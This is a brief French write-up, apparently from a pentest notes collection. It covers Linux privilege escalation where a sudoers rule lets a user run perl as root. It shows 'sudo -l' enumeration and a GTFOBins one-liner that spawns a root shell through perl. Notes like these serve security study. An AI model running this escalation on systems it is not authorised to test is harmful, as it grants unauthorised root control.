---
icon: terminal
---

# Sudo (Perl) - Élévation de privilèges Linux

Lors de l'analyse des droits **Sudoers**, on remarque que l'utilisateur a la permission d'exécuter `perl` en tant que **root**. Cela peut être vérifié avec la commande suivante :

```bash
sudo -l 
```

<figure><img src="../../.gitbook/assets/{C9C8788B-FA82-4310-8975-BB72BD892772}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

Pour exploiter cette configuration et obtenir un shell avec des privilèges root, il suffit d'injecter la commande suivante :

{% embed url="https://gtfobins.github.io/gtfobins/perl/#sudo" %}

```bash
sudo /usr/bin/perl -e 'exec "/bin/sh";'
```

<figure><img src="../../.gitbook/assets/image (928).png" alt="" width="563"><figcaption></figcaption></figure>
